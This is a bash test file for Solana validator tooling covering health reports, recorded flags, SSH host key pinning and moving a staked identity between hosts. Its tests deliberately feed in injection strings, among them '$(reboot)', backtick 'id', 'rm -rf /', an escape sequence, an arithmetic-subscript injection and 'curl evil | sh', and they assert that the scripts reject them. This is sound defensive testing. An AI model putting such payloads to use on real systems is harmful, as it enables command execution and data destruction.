  hc_healthy
  hc_set getEpochInfo '{"result":{"slotIndex":"$(reboot)","slotsInEpoch":[],"epoch":"x"}}'
  hc_set getVoteAccounts '{"result":{"current":["junk",{"lastVote":"x","activatedStake":null,"nodePubkey":7}]}}'
  out=$(hc_run)
  it "answers of the wrong shape are left out, not printed"
  assert_not_contains "$out" "reboot"
  it "and do not stop what could be read"
  assert_contains "$out" "behind=0"

  # system.sh, with the host's answers stubbed
  hl_host() {   # <health answer> <extra facts>
    printf '%s\n' '*echo ok*|ok' \
      "*system-facts*|agave_active=active\\nfd_enabled=disabled\\nfd_release=\\nfd_config=no$2" \
      "*key-info*|/home/sol/identity.json|/home/sol/staked_identity.json|$HC_ID" \
      "*host-health*|$1" \
      "*cat /home/sol/validator.sh*|#!/bin/bash\\nexec agave-validator \\\\\\\\\\n    --identity /home/sol/identity.json \\\\\\\\\\n    --vote-account $HC_VOTE \\\\\\\\\\n    --rpc-port 8899 \\\\\\\\\\n    --accounts /mnt/accounts \\\\\\\\\\n    --block-engine-url https://ny.mainnet.block-engine.jito.wtf \\\\\\\\\\n    --ledger /mnt/ledger"
  }
  hl=(--host 1.2.3.4 --ssh-key "$WORK/key")
  hl_host 'rpc=up\nbehind=0\nepoch=700\nepoch_pct=61\nleader_total=1200\nleader_left=340\nleader_in=1800\nvote=current\nvote_lag=2\nstake_sol=123456\nvote_here=yes' \
    '\nagave_since=273600\ndisk_ledger=61% 1.2T\ndisk_accounts=40% 800G\ndisk_root=20% 150G\nclock_synced=yes\nreboot_required=yes\nperch_active=active' > "$WORK/hl-ok.responses"
  out=$(STUB_RESPONSES="$WORK/hl-ok.responses" STUB_LOG="$WORK/hl-ok.log" system "${hl[@]}")

  # What the host answers is never arithmetic: bash would evaluate a name
  # there, and a subscript's command substitution with it.
  { hl_host 'rpc=up\nbehind=0\nleader_total=8\nleader_left=4\nleader_in=ADMIN_CANDIDATE' ''
    printf '%s\n' '*monarch@1.2.3.4 true|@fail' "*admin-candidates*|HOME[\$(touch $WORK/arith-ran)]"; } > "$WORK/hl-arith.responses"
  arith_out=$(STUB_RESPONSES="$WORK/hl-arith.responses" system "${hl[@]}"; echo "rc=$?")
  it "a leader-slot answer that is not a number is not evaluated"
  assert_eq "$(test -e "$WORK/arith-ran" && echo ran || echo clean)" "clean"
  assert_contains "$arith_out" "rc=0"
  assert_not_contains "$arith_out" "next in about"
  { hl_host 'rpc=up\nbehind=0' '\nfd_release=v1\\033]0;owned\\007\\r+x\nfd_enabled=enabled\nfd_active=active\nchk_root_owner=sol\nchk_keys=/home/sol/a.json /home/sol/b'"'"';id;'"'"'.json '; } > "$WORK/hl-esc.responses"
  esc_out=$(STUB_RESPONSES="$WORK/hl-esc.responses" system "${hl[@]}")
  it "a release name with an escape sequence in it is not printed"
  assert_not_contains "$esc_out" "zzspoof"
  it "a file name that would end the quoting is kept out of the command to paste"
  assert_contains "$esc_out" "'chmod 600 /home/sol/a.json'"
  assert_not_contains "$esc_out" ";id;"
  assert_contains "$esc_out" "whose names have unusual characters"

  it "system.sh shows which key the identity link points at, and its pubkey"
  assert_contains "$out" "Identity:        /home/sol/identity.json -> /home/sol/staked_identity.json  $HC_ID"
  it "and that this is the node the vote account votes through"
  assert_contains "$out" "this is the voting node"
  it "system.sh says the node is caught up and for how long it has run"
  assert_contains "$out" "Sync:            caught up, running for 3d 4h"
  it "system.sh shows the vote account's state, lag and stake"
  assert_contains "$out" "Vote account:    voting ($HC_VOTE), last vote 2 slots back, 123456 SOL active stake"
  it "system.sh turns slots until the next leader slot into time"
  assert_contains "$out" "Leader slots:    next in about 12m; 340 left of 1200 this epoch   (epoch 700, 61% through)"
  it "system.sh shows how full the ledger, accounts and root disks are"
  assert_contains "$out" "Disks:           ledger 61% used, 1.2T free   accounts 40% used, 800G free   / 20% used, 150G free"
  it "system.sh shows clock sync, a pending reboot and perch"
  assert_contains "$out" "Machine:         clock synchronised, a reboot is pending (package updates), perch is watching"
  it "the health check asks the RPC port validator.sh names, for this identity and vote account"
  assert_contains "$(cat "$WORK/hl-ok.log")" "port='8899'; identity='$HC_ID'; vote='$HC_VOTE'"
  it "the moves offered are still there below the health lines"
  assert_order "$out" "Leader slots:" "From here:"

  hl_host 'rpc=up\nbehind=42\nvote=delinquent\nvote_lag=9000\nvote_here=no\nleader_total=0\nleader_left=0' \
    '\nclock_synced=no\nreboot_required=no\nperch_active=inactive' > "$WORK/hl-bad.responses"
  out=$(STUB_RESPONSES="$WORK/hl-bad.responses" system "${hl[@]}")
  it "system.sh says how many slots behind the node is"
  assert_contains "$out" "Sync:            42 slots behind"
  it "system.sh makes a delinquent vote account stand out"
  assert_contains "$out" "Vote account:    DELINQUENT ($HC_VOTE), last vote 9000 slots back, as this node sees it"
  it "system.sh says when this host is not the voting node"
  assert_contains "$out" "this host is not the voting node"
  it "system.sh says an identity has no leader slots this epoch"
  assert_contains "$out" "Leader slots:    none this epoch for this identity"
  it "system.sh says when the clock is not synchronised and perch is not running"
  assert_contains "$out" "Machine:         clock NOT synchronised, perch is not running"

  hl_host 'rpc=down' '' > "$WORK/hl-down.responses"
  out=$(STUB_RESPONSES="$WORK/hl-down.responses" system "${hl[@]}")
  it "system.sh says when the RPC does not answer"
  assert_contains "$out" "Sync:            not read — the RPC on 127.0.0.1:8899 does not answer"
  it "and prints no disk or host line it has no facts for"
  assert_not_contains "$out" "Disks:"

  hl_host 'rpc=up\nbehind=$(reboot)\nvote=current\nstake_sol=1;id\nleader_total=`id`' \
    '\ndisk_ledger=$(reboot) 1T\nagave_since=1;reboot\nclock_synced=$(id)' > "$WORK/hl-hostile.responses"
  out=$(STUB_RESPONSES="$WORK/hl-hostile.responses" system "${hl[@]}")
  it "values that are not plain numbers or words are not shown"
  assert_not_contains "$out" "reboot"
  it "nor anything else the host put in their place"
  assert_not_contains "$out" "id\`"
  it "while the plain ones beside them still are"
  assert_contains "$out" "Vote account:    voting ($HC_VOTE)"

  hl_host 'rpc=up\nbehind=0' '\nagave_version=agave-validator 4.4.1 (src:1a2b3c4d; feat:123456, client:JitoLabs)' > "$WORK/hl-ver.responses"
  out=$(STUB_RESPONSES="$WORK/hl-ver.responses" system "${hl[@]}")
  it "system.sh shows the version the running validator reports"
  assert_contains "$out" "Runs:            Jito 4.4.1, sol.service active"
  it "the report alone does not print the arise.sh command"
  assert_not_contains "$out" "./arise.sh"
  it "nor the note about --tag"
  assert_not_contains "$out" "Each one asks"
  out=$(STUB_RESPONSES="$WORK/hl-ver.responses" system "${hl[@]}" --print)
  it "--print adds the note about --tag"
  assert_contains "$out" "add --tag <tag> to hold it to one"
  it "with nothing recorded, the arise.sh command still carries the vote account from validator.sh"
  assert_contains "$out" "--identity <staked_identity.json> --vote-account $HC_VOTE --network <mainnet|testnet>"

  hl_host 'rpc=up\nbehind=0' '\nagave_version=agave-validator $(reboot) 4.4.1' > "$WORK/hl-badver.responses"
  out=$(STUB_RESPONSES="$WORK/hl-badver.responses" system "${hl[@]}")
  it "a version answer that is not a version is not shown"
  assert_contains "$out" "Runs:            Jito, sol.service active"

  for net in "mainnet|5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d" "testnet|4uhcVJyU9pJkvQyS88uRDiswHXSCkY3zQawwpjk2NsNY"; do
    hl_host 'rpc=up\nbehind=0' '' | sed "s|    --rpc-port 8899|    --expected-genesis-hash ${net#*|} \\\\\\\\\\\\\\\\\\\\n    --rpc-port 8899|" > "$WORK/hl-net.responses"
    out=$(STUB_RESPONSES="$WORK/hl-net.responses" system "${hl[@]}" --print)
    it "the arise.sh command names ${net%%|*} when validator.sh has its genesis hash"
    assert_contains "$out" "--vote-account $HC_VOTE --network ${net%%|*} "
    assert_contains "$out" "--no-auto-disks --no-perch --client "
  done

  hl_host 'rpc=up\nbehind=0' '' | sed "s|    --vote-account $HC_VOTE |    --vote-account /home/sol/vote.json |" > "$WORK/hl-novote.responses"
  out=$(STUB_RESPONSES="$WORK/hl-novote.responses" system "${hl[@]}" --print)
  it "a vote account that could not be read stays a placeholder"
  assert_contains "$out" "--vote-account <pubkey> --network <mainnet|testnet>"
  # Colour: for a terminal only, and never a change to what is said
  ESC=$'\033'
  strip_colour() { sed -E "s/${ESC}\[[0-9;]*m//g"; }
  hl_host 'rpc=up\nbehind=0\nvote=current\nvote_lag=2\nvote_here=yes\nleader_total=8\nleader_left=4\nleader_in=600' \
    '\nagave_since=600\ndisk_ledger=92% 81G\ndisk_accounts=85% 200G\ndisk_root=20% 150G\nclock_synced=yes\nreboot_required=yes\nperch_active=active\nchk_groups=sol docker' > "$WORK/hl-colour.responses"
  plain=$(STUB_RESPONSES="$WORK/hl-colour.responses" system "${hl[@]}")
  colour=$(FORCE_COLOR=1 STUB_RESPONSES="$WORK/hl-colour.responses" system "${hl[@]}")
  it "output that is not going to a terminal has no colour codes"
  assert_not_contains "$plain" "$ESC"
  it "FORCE_COLOR=1 turns colour on without a terminal"
  assert_contains "$colour" "$ESC"
  it "with the colour taken out, the report says exactly what the plain one says"
  assert_eq "$(strip_colour <<<"$colour")" "$plain"
  it "NO_COLOR wins over FORCE_COLOR"
  assert_not_contains "$(NO_COLOR=1 FORCE_COLOR=1 STUB_RESPONSES="$WORK/hl-colour.responses" system "${hl[@]}")" "$ESC"
  it "what is well is green"
  assert_contains "$colour" "${ESC}[32mcaught up${ESC}[0m"
  it "a disk that is nearly full is red"
  assert_contains "$colour" "ledger ${ESC}[31m92% used${ESC}[0m"
  it "one that is filling up is yellow"
  assert_contains "$colour" "accounts ${ESC}[33m85% used${ESC}[0m"
  it "one with room is left plain"
  assert_contains "$colour" "/ 20% used"
  it "a pending reboot is yellow"
  assert_contains "$colour" "${ESC}[33ma reboot is pending${ESC}[0m"
  it "a host check that found something is marked in yellow"
  assert_contains "$colour" "${ESC}[33m!${ESC}[0m  sol is in the docker group"
  it "an inactive unit is not painted as active"
  hl_host 'rpc=down' '' | sed 's/agave_active=active/agave_active=inactive/' > "$WORK/hl-inactive.responses"
  assert_contains "$(FORCE_COLOR=1 STUB_RESPONSES="$WORK/hl-inactive.responses" system "${hl[@]}")" "sol.service ${ESC}[31minactive${ESC}[0m"
  it "the report is grouped: the validator, then the machine, then the releases"
  assert_order "$plain" "Leader slots:" "Disks:"
  assert_order "$plain" "Host checks:" "Newest releases:"

  it "in colour, a step of a long run is a heading on its own line"
  assert_contains "$(FORCE_COLOR=1 bash -c "source '${ROOT}/lib/hexis.sh'; log_info 'Step 4: Setting up disks'")" "▸ Step 4: Setting up disks"
  it "without colour it is the [INFO] line it always was"
  assert_eq "$(bash -c "source '${ROOT}/lib/hexis.sh'; log_info 'Step 4: Setting up disks'")" "[INFO]  Step 4: Setting up disks"
fi

if should_run "flags"; then
group "recorded arise.sh flags"
  # shellcheck source=../lib/hexis.sh
  source "${ROOT}/lib/hexis.sh"

  rec=$(arise_flags_record --host 1.2.3.4 --ssh-key /k/id --identity /k/staked.json --root-user root \
    --vote-account VoTe111 --network mainnet --client jito --jito-version v4.4.1-jito --no-xdp \
    --hexis --hexis-jup-key SECRETJUP --hexis-metrics-config 'host=https://m,db=d,u=u,p=SECRETPW' \
    --hexis-binary /local/agave-validator --metrics-config '' --swap-size 64G --restart --dry-run \
    --perch-label 'my box; rm -rf /' --client-version v4.4.2-jito --commission-bps 500)

  it "flags that describe the host are recorded"
  assert_contains "$rec" "--vote-account VoTe111"
  it "a flag with no value is recorded as itself"
  assert_contains "$rec" "--no-xdp"
  it "an old flag name is recorded under its current one, and the last value wins"
  assert_eq "$(grep -c -- '--client-version' <<<"$rec")/$(grep -- '--client-version' <<<"$rec")" "1/--client-version v4.4.2-jito"
  it "no Hexis credential is recorded"
  assert_not_contains "$rec" "SECRET"
  it "no credential flag is recorded even without its value"
  assert_not_contains "$rec" "--hexis-jup-key"
  it "the cluster metrics string is not recorded"
  assert_not_contains "$rec" "--metrics-config"
  it "paths on the operator's machine are not recorded"
  assert_not_contains "$rec" "/local/agave-validator"
  it "the identity path is not recorded"
  assert_not_contains "$rec" "staked.json"
  it "how the host is reached is not recorded"
  assert_not_contains "$rec" "--ssh-key"
  it "what only applied to that run is not recorded"
  assert_not_contains "$rec" "--restart"
  it "a value with shell characters is dropped with its flag"
  assert_not_contains "$rec" "--perch-label"
  it "the file says when it was written"
  assert_contains "$(arise_flags_date "$rec")" "$(date '+%Y-%m-%d')"

  it "the recorded flags read back as one line, in the order given"
  assert_eq "$(arise_flags_command "$rec")" \
    "--vote-account VoTe111 --network mainnet --client jito --client-version v4.4.2-jito --no-xdp --hexis --swap-size 64G --commission-bps 500"

  hostile=$(printf '%s\n' '# recorded 2026-01-02 03:04 CST' '--network mainnet' '--client jito; curl evil | sh' \
    '--swap-size $(reboot)' 'rm -rf /' '--ssh-key /tmp/planted' '--host 6.6.6.6' '--perch-label `id`' '--no-xdp')
  it "a tampered file gives only its plain flags"
  assert_eq "$(arise_flags_command "$hostile")" "--network mainnet --no-xdp"
  it "a value that is itself a flag does not carry a never-kept flag past the check"
  assert_eq "$(arise_flags_command "$(printf '%s\n' '--network mainnet' '--no-perch --confirm-format' '--swap-size --identity')")" "--network mainnet"
  it "a date line with anything else in it is not taken"
  assert_eq "$(arise_flags_date '# recorded 2026-01-02 $(reboot)')" ""

  fl_base=(--host 1.2.3.4 --ssh-key "$WORK/key" --identity "$WORK/id.json"
    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --client-version v4.4.1-jito)
  out=$(arise "${fl_base[@]}" --no-xdp --dry-run)
  it "arise.sh writes the flags file in the validator user's home, mode 600"
  assert_contains "$out" "write sol@1.2.3.4:/home/sol/.arise-flags (mode 600)"
  it "arise.sh records the flags it was given"
  assert_contains "$out" "--vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2"
  it "arise.sh does not record the key path"
  assert_not_contains "$(sed -n '/\.arise-flags (mode 600)/,/^$/p' <<<"$out")" "$WORK/key"

  # A Jito host as system.sh sees it, with and without a flags file
  fl_host() {
    printf '%s\n' '*echo ok*|ok' '*system-facts*|agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' \
      '*cat /home/sol/validator.sh*|#!/bin/bash\nexec agave-validator \\\\\n    --identity /home/sol/identity.json \\\\\n    --block-engine-url https://ny.mainnet.block-engine.jito.wtf \\\\\n    --ledger /mnt/ledger'
  }
  { fl_host
    printf '%s\n' '*head -n 100 /home/sol/.arise-flags*|# recorded 2026-11-28 14:03 CST\n--vote-account VoTe111\n--network mainnet\n--client jito\n--client-version v4.4.1-jito\n--commission-bps 500\n--swap-size $(reboot)'
  } > "$WORK/flags-host.responses"
  fl_host > "$WORK/flags-none.responses"
  out=$(STUB_RESPONSES="$WORK/flags-host.responses" system --host 1.2.3.4 --ssh-key "$WORK/key" --print)
  it "system.sh prints the arise.sh command with the recorded flags"
  assert_contains "$out" "--vote-account VoTe111 --network mainnet --commission-bps 500 --client agave --restart --identity <staked_identity.json>"
  it "system.sh says when they were recorded"
  assert_contains "$out" "with the flags arise.sh recorded on this host (2026-11-28 14:03 CST)"
  it "system.sh leaves a tampered line out of the command"
  assert_not_contains "$out" "reboot"

  out=$(STUB_RESPONSES="$WORK/flags-none.responses" system --host 1.2.3.4 --ssh-key "$WORK/key" --print)
  it "system.sh keeps the placeholders for a host with nothing recorded"
  assert_contains "$out" "--vote-account <pubkey> --network <mainnet|testnet>"
  it "and says that they are recorded from that run on"
  assert_contains "$out" "They are recorded on the host from that run on"
fi

if should_run "hostkey"; then
group "host key pinning"
  # shellcheck source=../lib/hexis.sh
  source "${ROOT}/lib/hexis.sh"
  # shellcheck source=../lib/remote.sh
  source "${ROOT}/lib/remote.sh"

  ssh-keygen -q -t ed25519 -N '' -C '' -f "$WORK/hostkey" <<<y >/dev/null 2>&1
  ssh-keygen -q -t ed25519 -N '' -C '' -f "$WORK/otherkey" <<<y >/dev/null 2>&1
  HK_FP=$(ssh-keygen -lf "$WORK/hostkey.pub" | awk '{print $2}')
  OTHER_FP=$(ssh-keygen -lf "$WORK/otherkey.pub" | awk '{print $2}')
  printf '# 1.2.3.4:22 SSH-2.0-OpenSSH\n1.2.3.4 %s\n' "$(cut -d' ' -f1,2 "$WORK/hostkey.pub")" > "$WORK/scan"
  pin() { KNOWN_HOSTS_FILE="$1" STUB_KEYSCAN="${3-$WORK/scan}" pin_host_key 1.2.3.4 "$2" 2>&1; }

  it "a host whose scanned key has the fingerprint is added to known_hosts"
  out=$(pin "$WORK/kh1" "$HK_FP"); rc=$?
  assert_eq "$rc" "0"
  it "the key that was added is the scanned one"
  assert_contains "$(cat "$WORK/kh1")" "$(cut -d' ' -f2 "$WORK/hostkey.pub")"

  it "a key already in known_hosts with the fingerprint needs no scan"
  out=$(STUB_LOG="$WORK/pin-known.log" pin "$WORK/kh1" "$HK_FP" /nonexistent); rc=$?
  assert_eq "$rc" "0"
  it "and the host is not asked for its keys again"
  assert_file_missing "$WORK/pin-known.log"
  it "and known_hosts is not added to twice"
  assert_eq "$(wc -l < "$WORK/kh1" | tr -d ' ')" "1"

  it "a host that offers a different key is refused"
  out=$(pin "$WORK/kh2" "$OTHER_FP"); rc=$?
  assert_eq "$rc" "1"
  it "the refusal names the key the host does offer"
  assert_contains "$out" "It offers: ${HK_FP}"
  it "nothing is written to known_hosts for a refused host"
  assert_file_missing "$WORK/kh2"

  it "a known_hosts entry with another key does not satisfy the fingerprint"
  out=$(pin "$WORK/kh1" "$OTHER_FP"); rc=$?
  assert_eq "$rc" "1"

  it "a host that answers with no key is refused"
  out=$(pin "$WORK/kh3" "$HK_FP" /nonexistent); rc=$?
  assert_contains "$out" "Could not read a host key"
  it "with a failing status"
  assert_eq "$rc" "1"

  it "a fingerprint that is not a SHA256 one is refused"
  out=$(pin "$WORK/kh3" "MD5:aa:bb:cc"); rc=$?
  assert_contains "$out" "must look like SHA256:"

  it "system.sh connects to nothing when the fingerprint does not match"
  out=$(KNOWN_HOSTS_FILE="$WORK/kh4" STUB_KEYSCAN="$WORK/scan" STUB_LOG="$WORK/pin-sys.log" \
    system --host 1.2.3.4 --ssh-key "$WORK/key" --host-key-fingerprint "$OTHER_FP")
  assert_contains "$out" "not connecting"
  it "ssh is never run for it"
  assert_not_contains "$(grep -v '^ssh-keyscan' "$WORK/pin-sys.log")" "1.2.3.4"

  it "system.sh with a matching fingerprint connects with strict host key checking"
  KNOWN_HOSTS_FILE="$WORK/kh5" STUB_KEYSCAN="$WORK/scan" STUB_LOG="$WORK/pin-sys-ok.log" \
    STUB_RESPONSES="$ROOT/test/fixtures/host-hexis.responses" \
    system --host 1.2.3.4 --ssh-key "$WORK/key" --host-key-fingerprint "$HK_FP" >/dev/null
  assert_contains "$(cat "$WORK/pin-sys-ok.log")" "StrictHostKeyChecking=yes"
  it "and never with accept-new"
  assert_not_contains "$(cat "$WORK/pin-sys-ok.log")" "accept-new"

  it "a pinned run accepts that key alone, whatever else known_hosts holds for the host"
  printf '1.2.3.4 %s\n' "$(cut -d' ' -f1,2 "$WORK/otherkey.pub")" > "$WORK/kh6"
  KNOWN_HOSTS_FILE="$WORK/kh6" STUB_KEYSCAN="$WORK/scan" STUB_LOG="$WORK/pin-only.log" \
    STUB_RESPONSES="$ROOT/test/fixtures/host-hexis.responses" \
    system --host 1.2.3.4 --ssh-key "$WORK/key" --host-key-fingerprint "$HK_FP" >/dev/null
  assert_contains "$(cat "$WORK/pin-only.log")" "UserKnownHostsFile=$WORK/arise-pinned/1.2.3.4 -o GlobalKnownHostsFile=/dev/null"
  assert_eq "$(cat "$WORK/arise-pinned/1.2.3.4")" "1.2.3.4 $(cut -d' ' -f1,2 "$WORK/hostkey.pub")"
  assert_not_contains "$(grep -v '^ssh-keyscan' "$WORK/pin-only.log" | grep -v 'arise-pinned')" "1.2.3.4"

  for script in ascend reawaken; do
    mode=upgrade; extra=(--hexis-binary "$WORK/binary")
    if [[ "$script" == reawaken ]]; then mode=status; extra=(--yes); fi
    it "$script.sh connects to nothing when the fingerprint does not match"
    out=$( (cd "$ROOT" && KNOWN_HOSTS_FILE="$WORK/kh-$script" STUB_KEYSCAN="$WORK/scan" STUB_LOG="$WORK/pin-$script.log" \
      ./"$script".sh "$mode" --host 1.2.3.4 --ssh-key "$WORK/key" "${extra[@]}" \
      --host-key-fingerprint "$OTHER_FP") 2>&1 )
    assert_contains "$out" "not connecting"
    it "$script.sh runs no ssh for it"
    assert_not_contains "$(grep -v '^ssh-keyscan' "$WORK/pin-$script.log" 2>/dev/null)" "1.2.3.4"
  done

  it "arise.sh connects to nothing when the fingerprint does not match"
  out=$(KNOWN_HOSTS_FILE="$WORK/kh-arise" STUB_KEYSCAN="$WORK/scan" STUB_LOG="$WORK/pin-arise.log" \
    arise --host 1.2.3.4 --ssh-key "$WORK/key" --identity "$WORK/id.json" \
    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --host-key-fingerprint "$OTHER_FP")
  assert_contains "$out" "not connecting"
  it "arise.sh runs no ssh for it"
  assert_not_contains "$(grep -v '^ssh-keyscan' "$WORK/pin-arise.log" 2>/dev/null)" "1.2.3.4"

  it "arise.sh warns when the host is unknown and no fingerprint was given"
  out=$(KNOWN_HOSTS_FILE="$WORK/kh-empty" arise --host 1.2.3.4 --ssh-key "$WORK/key" --identity "$WORK/id.json" \
    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --dry-run)
  assert_contains "$out" "is not in known_hosts"
  it "arise.sh does not warn about a host that is already known"
  out=$(KNOWN_HOSTS_FILE="$WORK/kh1" arise --host 1.2.3.4 --ssh-key "$WORK/key" --identity "$WORK/id.json" \
    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --dry-run)
  assert_not_contains "$out" "is not in known_hosts"
fi

# ---------------------------------------------------------------------------
# exchange.sh — move the staked identity between two running hosts
# ---------------------------------------------------------------------------
if should_run "exchange"; then
  echo "exchange.sh"
  exchange() { ( cd "$ROOT" && ./exchange.sh "$@" ) 2>&1; }
  X_STAKED=7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2
  X_U1=GdnSyH3YtwcxFvQrVVJMm1JhTS4QVX7MFsX56uJLUfiZ
  X_U2=DE1bawNcRJB9rVm3buyMVfr8mBEoyyu73NBovf2oXJsJ
  X_VOTE=CakcnaRDHka2gXyfbEd2d3xsvkJkqsLw2akB3zsN1D2S
  X_BIN=/home/sol/rel/bin/agave-validator
  X_FD=/home/sol/firedancer/firedancer
  # x_facts <key=value>... — one host's answers to the probe
  x_facts() {
    local kv out=""
    for kv in "$@"; do out+="FACT|${kv%%=*}|${kv#*=}\\n"; done
    printf '%s' "${out}PROBE_DONE"
  }
  X_FROM_AGAVE=(agave_active=active fd_active=inactive "vote_account=$X_VOTE" ledger=/mnt/ledger rpc_port=8899
    "agave_bin=$X_BIN" keygen=yes "staked=$X_STAKED" "unstaked=$X_U1" identity_link=staked_identity.json
    "identity_now=$X_STAKED" health=ok "vote_history_agave=/mnt/ledger/vote_history-$X_STAKED.bin")
  X_FROM_FD=(agave_active=inactive fd_active=active "vote_account=$X_VOTE" ledger=/mnt/ledger rpc_port=8899
    "fd_bin=$X_FD" fd_config=/home/sol/firedancer/config.toml fd_wait=yes "fd_vote_account=$X_VOTE" "fd_identity_now=$X_STAKED" fd_base=/mnt/ledger/firedancer keygen=yes "staked=$X_STAKED" "unstaked=$X_U1"
    "vote_history_fd=/mnt/ledger/firedancer/vote_history-$X_STAKED.bin")
  X_TO=(agave_active=active fd_active=inactive "vote_account=$X_VOTE" ledger=/mnt/ledger rpc_port=8899
    "agave_bin=$X_BIN" keygen=yes "staked=$X_STAKED" "unstaked=$X_U2" identity_link=unstaked_identity.json
    "identity_now=$X_U2" health=ok)
  X_TO_FD=(agave_active=inactive fd_active=active "vote_account=$X_VOTE" ledger=/mnt/ledger rpc_port=8899
    "fd_bin=$X_FD" fd_config=/home/sol/firedancer/config.toml fd_wait=yes "fd_vote_account=$X_VOTE" "fd_identity_now=$X_U2" fd_caught_up=1
    fd_base=/mnt/ledger/firedancer solana=/home/sol/rel/bin/solana keygen=yes "staked=$X_STAKED" "unstaked=$X_U2")
  # x_run <name> <from facts> <to facts> <ssh answers, \n separated> <exchange.sh arguments...>
  x_run() {
    local name="$1" from="$2" to="$3" answers="$4"; shift 4
    {
      printf '%s\n' "*exchange probe: from*|$from"
      printf '%s\n' "*exchange probe: to*|$to"
    } > "$WORK/$name.script-responses"
    { [[ -n "$answers" ]] && printf '%b\n' "$answers"; printf '%s\n' "*sol@1.1.1.1*cat /mnt/ledger*vote_history*|VOTEHISTORY" \
        "*@1.1.1.1 sudo*systemctl cat firedancer|[Service]\\nExecStart=$X_FD run --config /home/sol/firedancer/config.toml"; } > "$WORK/$name.responses"
    : > "$WORK/$name.scripts"; : > "$WORK/$name.ssh"
    out="$(STUB_RESPONSES="$WORK/$name.responses" STUB_SCRIPT_RESPONSES="$WORK/$name.script-responses" \
           STUB_SCRIPT_LOG="$WORK/$name.scripts" STUB_LOG="$WORK/$name.ssh" SUDO_PASS=pw \
           exchange --from 1.1.1.1 --to 2.2.2.2 --ssh-key "$WORK/key" "$@" </dev/null; echo "rc=$?")"
  }

  it "exchange.sh --help exits 0 and prints usage"
  assert_contains "$(exchange --help; echo "rc=$?")" "rc=0"
  assert_contains "$(exchange --help)" "Usage:"
  it "system.sh exchange hands everything to exchange.sh"
  assert_contains "$(system exchange --help)" "Usage: $ROOT/exchange.sh --from <host> --to <host>"
  assert_contains "$(system exchange --to 2.2.2.2)" "--from is required"
  assert_contains "$(system --help)" "exchange     Move the staked identity"
  it "--version prints the version in VERSION"
  assert_eq "$(system --version)" "arise $(cat "$ROOT/VERSION")"
  it "an installed copy names itself by ARISE_CMD in what it prints"
  assert_contains "$(ARISE_CMD=arise system --help)" "Usage: arise [goal]"
  assert_contains "$(ARISE_CMD=arise system --help)" "  arise jito --host <ip>"
  it "--from and --to are required"
  assert_contains "$(exchange --to 2.2.2.2)" "--from is required"
  assert_contains "$(exchange --from 1.1.1.1)" "--to is required"
  it "the same host twice is refused"
  assert_contains "$(exchange --from 1.1.1.1 --to 1.1.1.1 --ssh-key "$WORK/key")" "are the same host"

  # --- Agave to Agave ---
  x_run a2a "$(x_facts "${X_FROM_AGAVE[@]}")" "$(x_facts "${X_TO[@]}")" "*sol@2.2.2.2*contact-info*|Identity: $X_STAKED" --yes

  it "Agave to Agave: the move goes through"
  assert_contains "$out" "$X_STAKED now runs on 2.2.2.2"
  assert_contains "$out" "rc=0"

  it "the window is waited for on the host that holds the identity"
  assert_contains "$(grep 'wait-for-restart-window' "$WORK/a2a.ssh")" "sol@1.1.1.1 $X_BIN --ledger /mnt/ledger wait-for-restart-window --min-idle-time 2 --max-delinquent-stake 5 --skip-new-snapshot-check"

  it "the old host lets go before the new one takes, with the vote history in between"
  order="$(grep -v 'bash -s$' "$WORK/a2a.ssh" | sed -n -e 's/.*wait-for-restart-window.*/window/p' -e 's/.*sol@1.1.1.1.*set-identity.*unstaked.*/drop/p' \
    -e 's/.*sol@1.1.1.1 ln -sfn unstaked.*/link-old/p' -e 's/.*sol@1.1.1.1 cat .*vote_history.*/read-history/p' \
    -e 's/.*sol@2.2.2.2 cat > .*vote_history.*/write-history/p' -e 's/.*sol@2.2.2.2.*set-identity.*staked_identity.*/take/p' \
    -e 's/.*sol@2.2.2.2 ln -sfn staked.*/link-new/p' | tr '\n' ' ')"
  # The two ends of the copy start together, so either may be logged first
  order="${order/write-history read-history/read-history write-history}"
  assert_eq "$order" "window drop link-old read-history write-history take link-new "

  it "the vote history lands under the ledger of the new host, whole or not at all"
  assert_contains "$(cat "$WORK/a2a.ssh")" "cat > /mnt/ledger/vote_history-$X_STAKED.bin.exchange && test -s /mnt/ledger/vote_history-$X_STAKED.bin.exchange && mv /mnt/ledger/vote_history-$X_STAKED.bin.exchange /mnt/ledger/vote_history-$X_STAKED.bin"
  assert_contains "$(cat "$WORK/a2a.scripts")" "VOTEHISTORY"

  it "the new host is asked to require the vote history"
  assert_not_contains "$(cat "$WORK/a2a.ssh")" "--do-not-require-vote-history"

  it "neither host is given a way in to the other"
  assert_not_contains "$(cat "$WORK/a2a.ssh")" "scp"
  assert_not_contains "$(cat "$WORK/a2a.ssh")" "authorized_keys"
  assert_not_contains "$(cat "$WORK/a2a.ssh")" "ForwardAgent=yes"
  assert_contains "$(head -1 "$WORK/a2a.ssh")" "-o ForwardAgent=no -o ClearAllForwardings=yes"

  # --- Firedancer to Agave ---
  x_run f2a "$(x_facts "${X_FROM_FD[@]}")" "$(x_facts "${X_TO[@]}")" "*sol@2.2.2.2*contact-info*|Identity: $X_STAKED" --yes

  it "Firedancer to Agave: the move goes through"
  assert_contains "$out" "$X_STAKED now runs on 2.2.2.2"
  assert_contains "$out" "rc=0"

  it "the standby watches the leader schedule for the staked identity"
  assert_contains "$(grep 'wait-for-restart-window' "$WORK/f2a.ssh")" "sol@2.2.2.2 $X_BIN --ledger /mnt/ledger wait-for-restart-window --identity $X_STAKED --min-idle-time 2"

  it "Firedancer drops the identity as the validator user, with its config named"
  assert_contains "$(cat "$WORK/f2a.ssh")" "sol@1.1.1.1 $X_FD set-identity /home/sol/unstaked_identity.json --config /home/sol/firedancer/config.toml"
  assert_not_contains "$(cat "$WORK/f2a.ssh")" "sudo"

  it "the vote history is the file Firedancer set aside when it let go, when that is the newer one"
  X_VH=/mnt/ledger/firedancer/vote_history-$X_STAKED.bin
